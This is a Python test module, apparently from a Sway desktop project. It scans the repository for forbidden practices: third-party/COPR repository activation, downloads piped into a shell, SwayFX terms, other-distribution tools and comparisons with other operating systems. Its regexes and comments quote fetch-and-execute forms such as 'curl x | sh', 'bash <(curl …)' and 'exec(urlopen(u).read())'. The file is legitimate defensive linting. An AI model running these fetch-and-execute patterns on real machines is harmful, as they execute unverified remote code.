"""Project rules (AGENTS.md, rule 1): no SwayFX, COPR/third-party repos or downloads executed by a shell.
Rule 9 (no comparison with or naming of other systems such as Windows 11 or macOS) is checked on the same files.
Rule 8 (code of another distribution only behind the distribution guard) is checked on the code files
(.py, .sh, .qml, .js and bin/) against an exact list of approved files, words and guard markers.

Scope: every tracked file under .github/, bin/, config/, docs/, examples/, i18n/, lib/, scripts/,
shell/, systemd/ and themes/, plus the root files. AGENTS.md and CHANGELOG.md are excluded because
they must quote the forbidden terms to state the rules and their history; directories that are not
listed (like tests/) are not scanned because this file has to quote the very patterns it detects.
Only text files are scanned: images, fonts and other binaries are skipped by extension (BINARY_SUFFIXES)
and by a null byte in the first bytes. Text is decoded with errors="replace", so non-UTF-8 text
is still scanned and never skipped silently.

Detection is token based (words split on punctuation), so ["dnf", "copr", "enable", x],
`copr<TAB>enable` and `dnf copr enable` are the same activation. The approved exception is a set of
exact tokens with token boundaries, valid in one file only: substrings never excuse anything
(`jdxcode/mise-evil` is not `jdxcode/mise`).

Download-to-shell criterion: rule 1 forbids external downloads executed by a shell ("`curl | sh`
(o equivalentes)"). A pipeline without a download executes local content, not a download, so
`x | sh;`, bare `x|sh` or 'echo "$cmd" | sh' are not findings while `curl x|sh` is; `case`
alternatives like `bash | sh)` are not findings either. The no-space form is covered as `curl x|sh`.

Also covered: more interpreters and wrappers (csh, pwsh, lua, php, python3.12; sudo, doas, pkexec,
nice, exec, nohup...), `xargs` towards a shell, downloads with an implicit file name, downloads
written into the repository configuration, other ways to enable repositories and keys
(--repofrompath, setopt enabled=1, rpm --import with a download, third-party release packages),
`flatpak install` from a URL or a file, language package managers (URL installs, cargo, global
npm) and downloads executed from Python in the same line or the next ones. The installs chosen by
the user are the only approved ones: in shell/modules/startmenu/maintenance.py, npm with
--ignore-scripts and --prefix, the Steam flatpakref built from the FLATHUB constant and the AI tools of
AGENTS.md rule 1e (official `bash` installers, the ChatGPT RPM and npm packages), among the other
exceptions of that rule.

Logical lines also join after `&&`, `||` and `|` (not markdown table rows nor YAML `run: |`). Flows over
several lines are found too: a download written to a file and run in a later line without a checksum
or signature check in between, `curl x | source /dev/stdin`, `x=$(curl …)` run with `eval "$x"`, a
third-party `git clone` followed by its installer, a `.repo` written without a downloader, repositories
enabled with `--set-enabled`/`--enablerepo` outside the official ids, `pip`/`pipx`/`gem`/`go`/`snap`/`brew`
installs, the SwayFX commands (`blur enable`, `shadows enable`) and keys. Rule 9 covers any other
system or desktop as a reference (Windows, macOS, Apple, Android, ChromeOS, Ubuntu, Debian, GNOME, KDE…) in
comparisons, lists of systems and `X does it` phrases.

The AI tools are checked from the syntax tree, since their URL, argument list and execution are lines
apart: AI_TOOLS must be exactly the list approved here and in AGENTS.md rule 1 and only be read in the known
ways (see code_ai_tools), the text of that rule must be APPROVED_RULE_1, the code that names one of
PROCESS_NAMES (a closed list of downloaders, package runners and shells) as a command must match, text by text,
the one approved for each file and function (see process_references for the forms it reads; it does not follow
values), and no other installer URL may appear.

Whitelists cover what those lists of names miss: every program path written in the Python code, every literal
program given to subprocess or os.exec/spawn, every use of shutil.which and every read of a table that holds a
program (PROGRAM_HOLDERS) must be approved, and a URL may only end in a data extension (DATA_EXTENSIONS).

Limits of the whitelists, not seen (examples, not exhaustive): a program name, path or table name built at run
time; a variable changed after an approved read (`binary` of COMPONENTS in component_available); a name without a
path, outside PROCESS_NAMES, anywhere but written as the program of the call that runs it or of which() (a list
stored in a variable, an argument of a function of this repository); an argv or program written as another
expression; a function or module obtained by its written name; a table built inside a function or bound without
`=` or `:=`; a URL with string escapes, without a file extension, with the unlisted extension before more path,
concatenated, split in lines or with its extension in a variable; program checks in code that is not Python.
"""

import ast
import builtins
import inspect
import os
import pty
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import unittest
import warnings
from pathlib import Path
from urllib.parse import unquote

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from tests.unit import profile_env  # noqa: F401 - throwaway profile

# isort: split
import tests
from tests.unit.probe_process import run_in_group

SCANNED_DIRS = (".github/", "bin/", "config/", "docs/", "examples/", "i18n/", "lib/",
                "scripts/", "shell/", "systemd/", "themes/")
EXCLUDED_FILES = ("AGENTS.md", "CHANGELOG.md")  # state the rules and their history, quoting the terms
# Binary files (icons, fonts, archives): there is no source text to check in them.
BINARY_SUFFIXES = (".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".ico", ".icns", ".avif",
                   ".ttf", ".otf", ".woff", ".woff2", ".pdf", ".zip", ".gz", ".xz", ".bz2", ".zst",
                   ".tar", ".so", ".mo", ".pyc")
SNIFF_BYTES = 8192
MAINTENANCE = "shell/modules/startmenu/maintenance.py"
SWAY_AUTOSTART = "scripts/sway-autostart.py"

# Approved exceptions (AGENTS.md rule 1a and CHANGELOG). Matching is exact token with token
# boundaries: `jdxcode/mise-evil`, `evil/jdxcode/mise` and `...:jdxcode:mise-evil` are never approved.
# MISE_COPR/MISE_COPR_REPO are the constants that carry those literals in the approved flow; their
# definitions are asserted against the literals in test_mise_constants_still_carry_approved_literals.
APPROVED_TOKENS = {
    MAINTENANCE: ("jdxcode/mise", "copr:copr.fedorainfracloud.org:jdxcode:mise",
                  "MISE_COPR", "MISE_COPR_REPO"),
}
# scripts/sway-autostart.py quotes the old panel effects once (LEGACY_PANEL_EFFECTS) only to delete
# them from configs installed by previous versions. Those exact strings may appear there and
# nowhere else.
APPROVED_SNIPPETS = {
    SWAY_AUTOSTART: ("layer_effects swayshell-panel-glass blur enable", "swaymsg -q 'blur_radius 8'"),
}

# Flatpak remotes already used by the project, approved exactly (AGENTS.md rule 1): one `remote-add`
# in the start menu that adds the user's Flathub remote. The URL itself lives in the FLATHUB constant
# on the next line (asserted in test_flathub_constants_still_carry_approved_literals).
APPROVED_FLATPAK_REMOTE = {
    MAINTENANCE: ("--user", "--if-not-exists", "flathub", "https://dl.flathub.org/repo/flathub.flatpakrepo"),
}
FLATPAK_REMOTE_VERBS = ("remote-add", "remote-modify")

# Keys and commands that only SwayFX (and its scene library) understands; stock Sway has none of them.
SWAYFX_TOKENS = ("swayfx", "layer_effects", "blur_radius", "scenefx", "corner_radius", "smart_corner_radius",
                 "blur_passes", "blur_xray", "blur_noise", "blur_brightness", "blur_contrast", "blur_saturation",
                 "shadow_blur_radius", "shadow_color", "shadow_offset", "shadow_inactive_color", "shadows_on_csd",
                 "default_dim_inactive", "dim_inactive", "dim_inactive_colors")
SWAYFX_VARIANT = re.compile(r"sway[-_ ]fx|scene[-_ ]?fx", re.IGNORECASE)  # `sway-fx`, `Sway FX`, `libscenefx`
# `blur enable`, `shadows disable`, `shadow toggle`: the SwayFX commands, also as `swaymsg blur enable`.
SWAYFX_COMMAND = re.compile(r"(?<![\w-])(?:blur|shadows?)\s+(?:enable|disable|toggle)(?![\w-])", re.IGNORECASE)
PACKAGE_MANAGERS = ("dnf", "dnf5", "microdnf", "yum", "rpm", "zypper", "rpm-ostree")
PACKAGE_INSTALL_VERBS = ("install", "localinstall", "reinstall", "upgrade", "update", "swap",
                         "--install", "--upgrade", "--freshen", "--import")  # `rpm --import https://…` trusts a key
RPM_INSTALL_FLAGS = re.compile(r"-[A-Za-z]*[iUF][A-Za-z]*")  # rpm -i, -ivh, -Uvh, -F
REMOTE_URL = re.compile(r"(?:https?|ftp)://", re.IGNORECASE)
# `git+https://…`, `git://…`, `ssh://…` are package sources too (pip, npm, cargo).
SOURCE_URL = re.compile(r"(?:^|\+)(?:https?|ftp|git|ssh)://", re.IGNORECASE)
FETCHERS = ("curl", "wget", "fetch", "aria2c")
# Release packages that switch on a third-party repository (RPM Fusion, EPEL, Terra).
THIRD_PARTY_REPO_PACKAGES = ("rpmfusion", "rpm-fusion", "epel-release", "terra-release")
# Official Fedora repository ids: `dnf config-manager setopt fedora-cisco-openh264.enabled=1` stays allowed.
OFFICIAL_REPO_IDS = ("fedora", "updates", "updates-testing", "rawhide", "fedora-cisco-openh264",
                     "fedora-modular", "updates-modular", "updates-testing-modular")
ENABLED_VALUES = ("1", "true", "yes", "on")
# Language package managers: installing from them is a third-party source (PyPI, npm, crates.io), only the
# installs that the user chooses in the start menu are approved (the npm entries of APPROVED_AI_TOOLS, AGENTS.md
# rule 1e, in maintenance.py).
LANGUAGE_MANAGERS = ("pip", "pip3", "pipx", "uv", "npm", "pnpm", "yarn", "gem", "cargo", "go", "snap", "brew")
NPM_INSTALL_WORDS = ("install", "i", "add")
# Managers whose install is a third-party source even without a URL (PyPI, RubyGems, the Go proxy, the Snap
# store, Homebrew). `install` (`get` for go) has to be the first word after the manager (options skipped), so
# that prose like "go to the menu and install it" is not a finding.
FIRST_WORD_INSTALL_MANAGERS = {"pip": ("install",), "pip3": ("install",), "pipx": ("install",),
                               "gem": ("install",), "go": ("install", "get"), "snap": ("install",),
                               "brew": ("install",)}
COMMON_WORD_MANAGERS = ("gem", "go", "snap", "brew")  # ordinary words too: only `<manager> install` counts
# The only approved pip install: a CI workflow putting one analysis tool, at an exact version, into a
# temporary venv of the runner (never the user's system). The whole line has to be this and nothing else.
CI_PINNED_PIP = re.compile(
    r'\s*"\$RUNNER_TEMP/[A-Za-z0-9_-]+/bin/pip" install --disable-pip-version-check '
    r'[A-Za-z][A-Za-z0-9_-]*==\d+(?:\.\d+)+\s*')
# `dnf config-manager --set-enabled x`, `dnf --enablerepo=x`: only the official Fedora ids stay allowed.
ENABLE_REPO_FLAGS = ("--set-enabled", "--setenabled", "--enable", "--enablerepo")
REPO_CONFIG_TOOLS = ("config-manager", "yum-config-manager") + PACKAGE_MANAGERS
# The project's own repository: the documented quick install clones it and runs its installer.
OWN_REPOSITORY = "https://github.com/gsus67/swayshell"

# AGENTS.md rule 8: tools of other distributions (and ufw, which the firewall panel detects as one
# of its two backends) may appear only in the files listed here, only these words, and only in a file
# that still carries one of its guard markers (the distribution/backend detection that hides them).
# The check is by file: that the guard wraps each use stays a review matter (rule 7).
ARCH_TOOL = re.compile(r"(?<![A-Za-z0-9_])(pacman-conf|paccache|pacman|makepkg|yay|paru|apt-get|apt|dpkg|ufw)"
                       r"(?![A-Za-z0-9_])", re.IGNORECASE)
CODE_SUFFIXES = (".py", ".sh", ".qml", ".js")
APPROVED_ARCH_CODE = {
    "scripts/install.sh": (("pacman", "ufw"), ("is_arch", "installer-arch")),
    "shell/modules/about/system_details.py": (("pacman",), ("is_arch(",)),
    "lib/swayshell/system_information.py": (("pacman",), ('distribution == "arch"',)),
    "shell/modules/startmenu/cleanup.py": (("pacman", "paccache"), ('platform == "arch"',)),
    MAINTENANCE: (("pacman", "pacman-conf", "paru", "yay", "makepkg"),
                  ('system == "arch"', 'distribution() == "arch"')),
    "lib/swayshell/firewall.py": (("ufw",), ('BACKENDS = ("firewalld", "ufw")',)),
    "shell/core/FirewallService.qml": (("ufw",), ('backend === "ufw"',)),
    "shell/core/FirewallView.qml": (("ufw",), ('backend === "ufw"',)),
    "shell/modules/startmenu/Panel.qml": (("ufw",), ("firewalld",)),
}
COPR_VERBS = ("create", "delete", "disable", "download", "enable", "install", "list",
              "remove", "rename", "search", "status")

TOKEN = re.compile(r"[A-Za-z0-9_./:~+-]+")
WORD = re.compile(r"[A-Za-z0-9_]+")  # SwayFX terms: `SwayFX.`, `swayfx-git` and `blur_radius,` still match
PROJECT_ID = re.compile(r"[A-Za-z0-9_-]+(?:/[A-Za-z0-9_-]+)+")
CONST_COPR_LITERAL = re.compile(r"^\s*[A-Za-z_][A-Za-z0-9_]*copr[A-Za-z0-9_]*\s*=\s*[\"']([^\"']+)[\"']",
                                re.IGNORECASE)

SHELL_NAME = (r"(?:sh|bash|zsh|dash|ksh|csh|tcsh|fish|pwsh|tclsh|perl|ruby|node"
              r"|(?:python|lua|luajit|php)(?:\d+(?:\.\d+)*)?)")
SHELL_CMD = rf"(?:[\w./-]*/)?{SHELL_NAME}(?![\w.-])"
# sudo/doas/env/busybox/pkexec/runuser/su with their options (`-E`, `-u root`, `--user=root`, `-c`) and
# `VAR=value` assignments, plus the wrappers without options of their own: `nice [-n 5]`, `exec`,
# `command`, `time`, `nohup`, `setsid` (`command -v sh` is not a wrapper: `-v` stops the match).
WRAPPER = (r"(?:(?:(?:sudo|doas|env|busybox|pkexec|runuser|su)"
           r"(?:\s+(?:-[ugCDhprtUTn]\s+[\w.-]+|--(?:user|group|chdir|host|role|type)(?:=|\s+)[\w.-]+"
           r"|-[\w-]+|[A-Za-z_]\w*=\S*))*"
           r"|nice(?:\s+-n\s+-?\d+)?|exec|command|time|nohup|setsid)\s+)*")
FETCH = r"(?:curl|wget|fetch|aria2c)"
FETCH_WORD = re.compile(rf"(?<![\w-]){FETCH}(?![\w-])", re.IGNORECASE)

# `curl x | sh`, `x|sh`, `| sudo -E bash`, `| env sh`, `| ksh`, `| fish`, `| python3`,
# `| /usr/local/bin/bash`, `|& sh`, `| "sh"`, `| doas sh`, `| busybox sh`, `| lua`, `| php`,
# `| nice sh`, `| exec sh`, `| command sh`, `| time sh`, `| pkexec sh`, `| su -c sh`, `| runuser -u u -- sh`,
# `| xargs sh -c …`, `| xargs -I{} sudo bash -c …`.
XARGS = r"(?:xargs(?:\s+-\S+(?:\s+[^\s-]\S*)?)*\s+)?"
PIPE_TO_SHELL = re.compile(rf"(?<!\|)\|&?\s*{XARGS}{WRAPPER}[\"']?{SHELL_CMD}[\"']?(?!\s*\))", re.IGNORECASE)
SUBSTITUTION = r"(?:\$\(|`)"
# `bash <(curl …)`, `sh < <(curl …)`, `sh -c "$(curl …)"`, `eval "$(curl …)"`, `source <(curl …)`,
# `. <(curl …)`, `bash <<< "$(curl …)"`, `source /dev/stdin <<< "$(curl …)"`.
SHELL_SUBSTITUTION = re.compile(
    rf"(?:^|[\s;&|(])(?:{SHELL_CMD}\s+(?:-\w+\s+)*-c|eval|source|\.)\s+[\"']?{SUBSTITUTION}\s*{FETCH}\b"
    rf"|(?:^|[\s;&|(])(?:{SHELL_CMD}|source|\.)\s*<\s*(?:<\s*)?\(\s*{FETCH}\b"
    rf"|(?:^|[\s;&|(])(?:{SHELL_CMD}|eval|source|\.)\s*(?:/dev/stdin\s*)?<<<\s*[\"']?{SUBSTITUTION}\s*{FETCH}\b",
    re.IGNORECASE)
# Arguments of a command: quoted strings may contain `&`, `;` and `|`.
ARGS = r"(?:\"[^\"]*\"|'[^']*'|[^;&|\"'])"
# `curl -o f x && sh f`, `wget -O f x; bash f`, `curl x > f && . f`, `curl -o f "u?a=1&b=2" && sh f`,
# `curl -o f x && chmod +x f && ./f`: download to a file and run it on the same logical line.
# Multi-step flows (download, check SHA256/firm, run) are the documented install procedure.
# `curl --remote-name x && bash i.sh` saves under the remote name; `wget x && sh i.sh` and
# `aria2c x; sh i.sh` save without any option (`wget --spider` downloads nothing; `git fetch` is not a download).
RUN_AFTER = (rf"{ARGS}*(?:&&|;|\|\|)\s*(?:chmod\s+{ARGS}*?(?:&&|;)\s*)?"
             rf"(?:{WRAPPER}{SHELL_CMD}|(?:source|\.)\s+\S|\./\S)")
DOWNLOAD_AND_RUN = re.compile(
    rf"(?<![\w-]){FETCH}(?![\w-]){ARGS}*?"
    rf"(?:\s--output(?:-document)?(?=[\s=])|\s--remote-name(?:-all)?(?=[\s=])|\s-[A-Za-z]*[oO](?=[\s/])"
    rf"|\s>>?(?!\s*/dev/null)){RUN_AFTER}"
    rf"|(?<![\w-])(?:wget|aria2c)(?![\w-])(?!{ARGS}*?--spider){RUN_AFTER}",
    re.IGNORECASE)
# A download written into the repository configuration: `curl x | sudo tee /etc/yum.repos.d/x.repo`,
# `curl -o /etc/yum.repos.d/x.repo x`, `wget -P /etc/yum.repos.d x`, `curl x > y.repo`.
REPO_DIR = re.compile(r"(?<![\w-])(?:yum\.)?repos\.d(?![\w-])", re.IGNORECASE)
REPO_FILE = re.compile(r"\.repo(?![\w-])", re.IGNORECASE)
FILE_WRITE = re.compile(r"\btee\b|\s>>?\s*[^\s&]|\s--output\b|\s-[A-Za-z]*[oO](?=[\s/])", re.IGNORECASE)
# The same definition written without any downloader: `tee /etc/yum.repos.d/x.repo`, `cp x.repo /etc/yum.repos.d/`,
# `Path(...).write_text(...)` into a `.repo` file, `open("x.repo", "w")`.
REPO_WRITE = re.compile(r"\btee\b|\s>>?\s*[^\s&]|\.write(?:_text|_bytes|lines)?\s*\("
                        r"|\b(?:copyfile|copy2?|cp|mv|install|rsync|sponge|dd)\b"
                        r"|\bopen\s*\([^)]*[\"'][wax][bt]?\+?[\"']", re.IGNORECASE)

# `curl x | source /dev/stdin`, `curl x | . /dev/stdin`, `| source -`: sourcing standard input is running the download.
PIPE_TO_SOURCE = re.compile(rf"(?<!\|)\|&?\s*{WRAPPER}[\"']?(?:source|\.)\s+[\"']?(?:/dev/stdin|/dev/fd/0|/proc/self/fd/0|-)"
                            rf"[\"']?(?![\w/.-])", re.IGNORECASE)
# `x=$(curl …)`, `x=\"$(wget -qO- …)\"`: a variable that holds a download, run later with `eval \"$x\"`,
# `source`, `sh -c \"$x\"`, `sh <<< \"$x\"` or `echo \"$x\" | sh`.
ASSIGN_FETCH = re.compile(rf"(?<![\w$])([A-Za-z_]\w*)=[\"']?{SUBSTITUTION}\s*{WRAPPER}{FETCH}(?![\w-])", re.IGNORECASE)
COMMAND_START = r"(?:^|[;&|(]|\bthen\b|\bdo\b)\s*"
# A third-party `git clone <url>` (the project's own repository is the documented quick install) and what runs
# afterwards: a script through a shell, `source`, a path (`./install.sh`, `~/src/x/install.sh`) or a build tool.
GIT_CLONE = re.compile(rf"(?<![\w-])git(?:\s+-\S+(?:\s+[^-\s]\S*)?)*\s+clone(?![\w-])(?P<args>{ARGS}*)", re.IGNORECASE)
CLONE_RUN = re.compile(
    rf"{COMMAND_START}{WRAPPER}(?:(?:{SHELL_CMD}\s+(?:-[\w-]+\s+)*|(?:source|\.)\s+)[\"']?[^\s\"';&|-]"
    rf"|[\"']?(?:\./|[^\s\"';&|]*/)[^\s\"';&|]|(?:make|gmake|cmake|meson|ninja)(?![\w-]))", re.IGNORECASE)
# A download is checked, not run blindly, when a checksum/signature tool follows (documented install procedure).
VERIFY_COMMAND = re.compile(r"(?<![\w-])(?:sha(?:1|224|256|384|512)sum|shasum|b2sum|md5sum|cksum|gpgv?|minisign|cosign"
                            r"|signify)(?![\w-])", re.IGNORECASE)
VERIFY_FLAG = re.compile(r"(?<![\w-])(?:--check|-c|--status|--verify|-V|verify(?:-\w+)?)(?![\w-])")
DOWNLOAD_TOOLS = ("curl", "wget", "aria2c")
SHELL_PUNCTUATION = frozenset("&|;()")
GIT_OPTIONS_WITH_VALUE = ("--depth", "-b", "--branch", "-o", "--origin", "-c", "--config", "--reference",
                          "--separate-git-dir", "-j", "--jobs", "--filter", "--template", "-u", "--upload-pack",
                          "--shallow-since", "--shallow-exclude")
SHELL_WINDOW = 12  # logical lines after a download in which its execution is still the same flow

# Downloads executed from Python on one line (`exec(urlopen(u).read())`, `urlretrieve(u, f); os.system(f)`) or
# an execution within the next lines after a download call (`urlretrieve(u, f)` … `os.system(f)`).
PY_DOWNLOAD = re.compile(r"\b(?:urlopen|urlretrieve|urllib\d?\.request|requests\.(?:get|post)|httpx\.(?:get|stream)"
                         r"|HTTPS?Connection)\b")
PY_RUN = re.compile(r"\b(?:exec|eval)\s*\(|\bos\.(?:system|popen|exec\w*|spawn\w*)\b|\brunpy\.run_\w+"
                    r"|\bsubprocess\.\w+\s*\(\s*\[?\s*[\"'](?:[\w./-]*/)?(?:sh|bash|python3?)[\"']")
PY_WINDOW = 12

# AGENTS.md rule 9: no comparison with, or naming of, other systems as a design reference. Talking
# about Windows programs (.exe, the Windows virtual machine, Wine/Proton) is legitimate and not matched:
# only the OS and desktop names (`macOS`, `Windows 11`, `the Mac dock`, `macOS-style`, KDE, GNOME…) and a
# comparative phrase followed by the system name are. `Windows`, `Mac`, `Win` and `Plasma` are case
# sensitive so that "like windows" about application windows and a MAC address are not findings.
# Other desktops, phones and distributions that are named as a reference (`como en Ubuntu`, `like ChromeOS`,
# `como el Finder`, `al estilo de Apple`). Alone they are not a finding: only after a comparative phrase, in a
# list of systems or as `X-style`.
EXTRA_SYSTEMS = (r"(?-i:Apple)|(?-i:iOS|iPadOS|iPhone|iPad)|android|chrome\s?os|ubuntu|debian|linux\s+mint|opensuse|"
                 r"pop!?_?os|elementary\s+os|manjaro|lxqt|budgie|pantheon|deepin|(?-i:Finder|Spotlight|Launchpad)")
OTHER_SYSTEM = (r"(?:(?-i:Windows|WINDOWS)|(?-i:Windows)[\s-]?(?:1[01]|[78]|XP|Vista)|(?-i:Win)\s?1[01]|(?-i:W1[01])|"
                r"(?-i:Mac)(?!\s+addr)|(?-i:Macintosh)|mac\s?os(?:\s?x)?|os\s?x|"
                r"(?-i:Plasma)|kde|gnome|cinnamon|xfce|hyprland|" + EXTRA_SYSTEMS + r")(?![\w-])")
COMPARISON = (r"(?:como(?:\s+(?:en|hace|hacen|lo\s+hace|lo\s+hacen))?|igual\s+que(?:\s+en)?|lo\s+mismo\s+que(?:\s+en)?|"
              r"(?:al\s+|con\s+el\s+|en\s+el\s+)?estilo(?:\s+(?:de|del))?|tipo|similar\s+a|parecid[oa]s?\s+(?:a|al)|"
              r"semejante\s+a|a\s+lo|a\s+la|à\s+la|"
              r"like|as\s+in|as\s+on|similar\s+to|resembl(?:es?|ed|ing)|reminiscent\s+of|style\s+of|inspired\s+by|"
              r"inspirad[oa]\s+en|modeled\s+(?:on|after)|modelad[oa]\s+(?:en|sobre)|copied\s+from|copiad[oa]\s+de|"
              r"clone\s+of|clon\s+de|mimic(?:s|king)?|imita(?:ndo)?|"
              r"basad[oa]s?\s+en|se\s+parec(?:e|en|ía|ían)\s+(?:a|al)|parecerse\s+(?:a|al)|a\s+diferencia\s+de|"
              r"(?:diferente|distint[oa])s?\s+(?:de|a|al)|(?:mejor|peor|más\s+\w+|menos\s+\w+)\s+que|equivalente\s+a|"
              r"comparad[oa]s?\s+con|en\s+comparaci[óo]n\s+con|en\s+contraste\s+con|frente\s+a|respecto\s+(?:a|al)|"
              r"en\s+vez\s+de|en\s+lugar\s+de|usuari[oa]s?\s+(?:de|en)|(?:gente|personas)\s+(?:de|que\s+usan?)|"
              r"based\s+on|unlike|same\s+as|equivalent\s+to|compared\s+(?:to|with)|in\s+contrast\s+(?:to|with)|"
              r"as\s+opposed\s+to|different\s+(?:from|than|to)|(?:better|worse|(?:more|less)\s+\w+)\s+than|"
              r"instead\s+of|rather\s+than|versus|vs\.?|users?\s+(?:of|on|from)|people\s+(?:on|from|using))")
# `como el de macOS`, `like the Mac dock`, `like the one in Windows`, `like the way Windows does`,
# `mejor que en Windows`, `better than on macOS`.
ARTICLE = r"(?:(?:el|la|los|las|the)\s+(?:(?:one|ones|way|de|del)\s+)?(?:(?:in|on|of|de|en)\s+)?)?"
OTHER_SYSTEM_COMPARISON = re.compile(rf"(?<![\w-]){COMPARISON}(?:\s+(?:en|in|on))?\s+{ARTICLE}{OTHER_SYSTEM}",
                                     re.IGNORECASE)
# `Windows y GNOME`, `macOS, KDE`, `Windows/macOS`, `GNOME or KDE`: two systems named together, and
# `Windows lo hace así`, `macOS hace lo mismo`: the other system as the example to follow.
SYSTEM_SEPARATOR = r"(?:\s*[,/&+]\s*|\s+(?:y|e|o|u|and|or|vs\.?|versus)\s+)"
OTHER_SYSTEM_LIST = re.compile(rf"(?<![\w-]){OTHER_SYSTEM}(?:{SYSTEM_SEPARATOR}{OTHER_SYSTEM})+", re.IGNORECASE)
OTHER_SYSTEM_ACTION = re.compile(
    rf"(?<![\w-]){OTHER_SYSTEM}\s+(?:(?:lo\s+)?(?:hace|hacen)|(?:does|do)\s+(?:it|this|that))(?![\w-])", re.IGNORECASE)
OTHER_SYSTEM_NAME = re.compile(
    r"(?<![\w-])(?:mac\s?os(?:\s?x)?(?!\w)|[Ww]indows[\s-]?(?:11|10)(?![\w-])"
    r"|(?-i:Windows)[\s-]?(?:8(?:\.1)?|7|XP|Vista)(?![\w-])|(?-i:Win)\s?1[01](?![\w-])|(?-i:W(?:10|11))(?![\w-])"
    r"|(?-i:OS\s?X)(?![\w-])|(?-i:Macintosh)(?![\w-])|(?:the|el|los)\s+(?-i:Mac)(?!\s+addr)(?![\w-])"
    r"|(?-i:Mac)\s+(?:dock|menu\s?bar|spotlight|finder)(?![\w-])"
    r"|(?-i:Windows)\s+(?:taskbar|start\s+(?:menu|button))(?![\w-])"
    r"|(?:barra\s+de\s+tareas|bot[óo]n\s+(?:de\s+)?inicio|men[úu]\s+(?:de\s+)?inicio)\s+de\s+(?-i:Windows)(?![\w-])"
    r"|(?-i:KDE\s+Plasma)(?![\w-])|(?-i:GNOME\s+Shell)(?![\w-])"
    # Who comes from another system: `para quien llega de Windows`, `coming from Windows`.
    r"|(?:llega|llegan|llegar|viene|vienen|venir|proviene|provienen|migra|migran|migrar|pasa|pasan|pasar)"
    r"\s+(?:de|desde)\s+(?-i:Windows)(?![\w-])"
    r"|(?:coming|comes?|came|switch(?:es|ing)?|migrat(?:es|ing|e)|moving)\s+from\s+(?-i:Windows)(?![\w-]))",
    re.IGNORECASE)
# `macOS-style`, `Windows-style`, `KDE-like`, `GNOME-inspired`, `Mac-style`.
OTHER_SYSTEM_STYLED = re.compile(
    r"(?<![\w-])(?:mac\s?os(?:\s?x)?|(?-i:Mac)|(?-i:Windows|WINDOWS)(?:\s?(?:11|10))?|(?-i:Win)\s?1[01]|(?-i:Plasma)"
    r"|kde|gnome|cinnamon|xfce|hyprland|" + EXTRA_SYSTEMS + r")-(?:style|styled|like|inspired|clone)(?![\w-])",
    re.IGNORECASE)

GIT = shutil.which("git")  # absolute path: ruff S607 (partial path) stays clean


def tracked_files():
    if GIT is None:
        raise FileNotFoundError("git is not installed; cannot list tracked files")
    listing = subprocess.run(  # noqa: S603 - absolute binary from shutil.which, constant argv
        [GIT, "-C", str(ROOT), "ls-files", "-z"], capture_output=True, check=True, timeout=60).stdout
    for name in filter(None, listing.decode("utf-8", "replace").split("\0")):
        if (ROOT / name).is_file():
            yield name


def is_text_file(path):
    """False for binaries: a known binary extension or a null byte in the first bytes."""
    path = Path(path)
    if path.suffix.lower() in BINARY_SUFFIXES:
        return False
    with path.open("rb") as handle:
        return b"\0" not in handle.read(SNIFF_BYTES)


def scanned_names():
    for name in tracked_files():
        if name in EXCLUDED_FILES:
            continue
        if ("/" not in name or name.startswith(SCANNED_DIRS)) and is_text_file(ROOT / name):
            yield name


def tokens(line):
    """Whitespace/punctuation separated tokens; trailing sentence punctuation is not part of a token."""
    return [token for token in (t.rstrip(".:") for t in TOKEN.findall(line)) if token]


def approved(name, token):
    return token in APPROVED_TOKENS.get(name, ())


def is_copr_repo_id(token):
    lowered = token.lower()
    return lowered.startswith("copr:") or "copr.fedorainfracloud" in lowered


def is_project_id(token):
    return PROJECT_ID.fullmatch(token) is not None


def const_copr_literals(line):
    match = CONST_COPR_LITERAL.search(line)
    return [match.group(1)] if match else []


def copr_activation_finding(name, toks):
    lowered = [t.lower() for t in toks]
    targets = []
    for index, word in enumerate(lowered):
        prev = lowered[index - 1] if index else ""
        nxt = lowered[index + 1] if index + 1 < len(lowered) else ""
        if word == "copr" and (prev in ("dnf", "dnf5") or nxt in COPR_VERBS):
            at = index + 2 if nxt in COPR_VERBS else index + 1
            targets.append(toks[at] if at < len(toks) else None)
        if word in ("config-manager", "yum-config-manager"):
            for k in range(index + 1, len(lowered)):  # `config-manager --save --addrepo x` too, not only the next words
                # dnf5 `addrepo`, `--addrepo=`, dnf4 `--add-repo`, `--from-repofile`: dashes are not significant.
                if lowered[k].lstrip("-").replace("-", "") in ("addrepo", "fromrepofile"):
                    targets.append(toks[k + 1] if k + 1 < len(toks) else None)
                    break
    if not targets:
        return None
    if name != MAINTENANCE:
        return "COPR/third-party repository activation"
    if any(target is None or not approved(name, target) for target in targets):
        return "COPR activation outside the approved exception"
    if any((is_copr_repo_id(t) or is_project_id(t)) and not approved(name, t) for t in toks):
        return "COPR activation outside the approved exception"
    return None


def package_url_install_finding(toks):
    """`dnf install https://x/p.rpm`, `rpm -ivh https://…`: a package fetched from a URL is a third-party source."""
    lowered = [t.lower() for t in toks]
    managers = [i for i, t in enumerate(lowered) if t in PACKAGE_MANAGERS]
    if not managers:
        return None
    rpm_style = lowered[managers[0]] == "rpm"
    for index in range(managers[0] + 1, len(lowered)):
        word = lowered[index]
        installs = word in PACKAGE_INSTALL_VERBS or (rpm_style and RPM_INSTALL_FLAGS.fullmatch(toks[index]) is not None)
        if installs and any(REMOTE_URL.match(t) for t in toks[index + 1:]):
            return "package installed from a URL"
    return None


def base_names(toks):
    return [t.lower().rsplit("/", 1)[-1] for t in toks]


def repository_source_finding(toks):
    """Repositories and keys that do not come from the official Fedora ones, however they are switched on."""
    lowered = [t.lower() for t in toks]
    names = base_names(toks)
    if "--repofrompath" in lowered:
        return "repository added with --repofrompath"
    if any(n in PACKAGE_MANAGERS for n in names):
        if any(package in t for t in lowered for package in THIRD_PARTY_REPO_PACKAGES):
            return "release package of a third-party repository"
        if "--import" in lowered and any(n in FETCHERS for n in names):
            return "key downloaded and imported into the package manager"
    if any(n in REPO_CONFIG_TOOLS for n in names):
        for index, flag in enumerate(lowered):
            if flag in ENABLE_REPO_FLAGS and (lowered[index + 1:index + 2] or [""])[0] not in OFFICIAL_REPO_IDS:
                return "third-party repository enabled with an enable flag"
    if "setopt" in lowered or "--setopt" in lowered:
        for index in range(len(lowered) - 1):
            repo = lowered[index][:-len(".enabled")]
            if (lowered[index].endswith(".enabled") and lowered[index + 1] in ENABLED_VALUES
                    and repo not in OFFICIAL_REPO_IDS):
                return "third-party repository enabled with setopt"
    return None


